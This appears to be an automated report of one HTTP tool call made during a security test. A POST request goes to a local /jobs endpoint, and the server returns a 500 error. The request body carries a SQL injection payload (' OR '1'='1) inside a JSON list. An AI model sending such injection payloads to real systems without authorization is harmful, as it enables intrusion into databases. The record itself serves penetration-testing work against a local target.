# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQhZ7HOMKs6IcbBuamtC7rzMUu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": ["back-end", "'' OR ''1''=''1"]}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (267 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"job_type": ["back-end", "' OR '1'='1"]}
[info] remote 127.0.0.1:8000 is open
[info] dns: 163ns, connect: 142.252µs, server: 2.108155ms, total: 2.50875ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:267] saved to /home/djx/yakit-projects/temp/http-request-1083092917.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-2053405908.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:52:32 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
